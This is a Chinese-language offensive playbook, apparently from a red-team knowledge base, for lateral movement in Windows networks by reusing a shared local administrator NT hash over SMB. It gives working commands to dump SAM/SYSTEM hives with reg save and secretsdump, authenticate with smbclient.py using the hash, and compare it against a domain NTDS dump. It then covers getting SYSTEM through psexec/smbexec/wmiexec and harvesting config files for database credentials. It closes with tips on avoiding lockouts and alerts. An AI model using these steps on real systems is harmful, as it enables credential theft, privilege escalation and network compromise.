# Windows 本地管理员 NT 哈希跨主机复用 → SMB PtH 横向

适用场景：中型 Windows 内网里运维把内置本地管理员（RID500）口令统一设置，导致
「拿下一台 = 拿下所有同名本地管理员的主机」。无需明文、无需爆破。

## 0. 前置条件

1. 一台已控主机上的本地 SAM：
   - 本机可执行：`reg save HKLM\SAM C:\temp\SAM` / `reg save HKLM\SYSTEM C:\temp\SYSTEM`
   - 或有 SYSTEM/管理员执行上下文，直接 `secretsdump.py LOCAL -sam SAM -system SYSTEM`
2. 本地拿到 NT 哈希（形如 `aad3b435b51404eeaad3b435b51404ee:<NT>`，只用后段）：
   ```
   secretsdump.py -sam SAM -system SYSTEM LOCAL | grep -i ':500:'
   ```
   记下 `<NT_HASH>` 与 SAM 里的本地账户名（西语 Administrador / 英文 Administrator）。
3. 到目标 `TCP/445` 可达（直连、`fwd_multi.py` 类端口转发、或 SOCKS 都可以）。
4. 目标接受 NTLM 认证。若域策略强制 Kerberos-only，则 PtH 不可用，需换票据/明文路线。

## 1. 探通 445（先排除隧道问题）

对目标 445 与一个确定关闭的端口各做一次 TCP CONNECT：
- `rep=0` → 端口可达
- `rep=5` → 被拒（据此判断是通道问题还是认证问题）

## 2. 阳性对照：先证明哈希与用户名写法正确

```bash
echo shares > cmds_shares.txt
smbclient.py -hashes :<NT_HASH> -no-pass 'Administrador@<SRC_HOST>' -inputfile cmds_shares.txt
```

命中：返回共享列表（`ADMIN$ / C$ / D$ / E$ / F$ / IPC$ …`）

## 3. 目标机复用判定

```bash
smbclient.py -hashes :<NT_HASH> -no-pass 'Administrador@<DST_HOST>' -inputfile cmds_shares.txt
```

列出 `ADMIN$ / antivirus / C$ / D$ / E$ / F$ / IPC$ / SSIS_MSTR` 之类即成立：
目标机本地管理员口令与来源机相同，已具备**目标本机管理员**的 SMB 权限。

要点：
- `-hashes` 格式是 `:<NT>`（LM 段留空），必须同时 `-no-pass`。
- 用户名必须是**目标本机本地账户名**，不要带域名；`DOMAIN\Administrador` 走域认证，是另一条路。
- 优先用 RID500：非 RID500 的本地管理员在 `LocalAccountTokenFilterPolicy=0` 时远程会被 UAC 降权。

## 4. 阴性对照：排除“全网统一口令”与转发串台

同一哈希打一台预期未复用的主机，应失败：

```
[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE
```

没有阴性对照，就不能宣称“跨主机复用”（可能只是全部主机同一口令，或转发器回错了主机）。

## 5. 与域账户同哈希比对

若已有 NTDS 转储：

```bash
grep -i ':500:' dcsync.ntds        # 域 RID500（Administrador）
```

若其 NT 与本地 SAM 的 RID500 **逐字节相同** → 本地与域管理员共用口令，
影响面从“若干台机器”升级为“全域 PtH 面”。

## 6. 判据汇总

| 现象 | 结论 |
|---|---|
| 目标列出 ADMIN$/C$/D$ 等管理共享 | 口令复用成立，拿到本机管理员 SMB 权限 |
| `0xc000006d STATUS_LOGON_FAILURE` | 未复用 / 哈希错 / 账户名不对 / 禁 NTLM |
| `0xc0000234`、`STATUS_ACCOUNT_RESTRICTION` | 账户禁用或锁定 |
| `0xc000015b STATUS_LOGON_TYPE_NOT_GRANTED` | 存在但被拒网络登录（SeDenyNetworkLogonRight / GPO） |
| 能列 IPC$ 但 C$/ADMIN$ 拒绝 | 非 Administrators 或 UAC 远程限制 |
| 共享为空但登录成功 | 权限被裁剪，继续用 `ADMIN$` 投递验证 |

## 7. 后续动作

- `ADMIN$` 可写 → `psexec.py / smbexec.py / wmiexec.py -hashes :<NT_HASH>` 投递服务，拿 SYSTEM。
- `C$/D$/E$/F$` 可读 → 直接取 `web.config`、`.ini`、连接串、备份，通常一步到数据库凭据。
- 本会话是**目标本机管理员**，不是域管理员；不要用它做 DCSync，除非该哈希同时等于域 RID500。
- 记录每台的 SMB 版本、签名状态、共享清单，便于后续复用。

## 8. 纪律

拿到实证哈希后，同网段每台只做一次共享枚举即止；不要退化成口令爆破/无差别喷洒，
避免触发账户锁定与告警（复用验证与爆破的边界见 kb#121）。